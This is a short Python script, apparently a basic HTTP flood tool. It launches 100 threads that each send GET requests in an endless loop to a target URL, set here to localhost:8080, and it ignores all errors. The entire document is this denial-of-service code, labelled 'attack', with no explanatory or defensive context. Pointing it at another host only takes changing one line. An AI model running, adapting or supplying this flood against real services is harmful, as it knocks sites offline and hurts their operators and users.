import requests
import threading

target = "http://localhost:8080"

def attack():
    while True:
        try:
            requests.get(target)
            print("Request sent")
        except:
            pass

for i in range(100):  # number of threads
    thread = threading.Thread(target=attack)
    thread.start()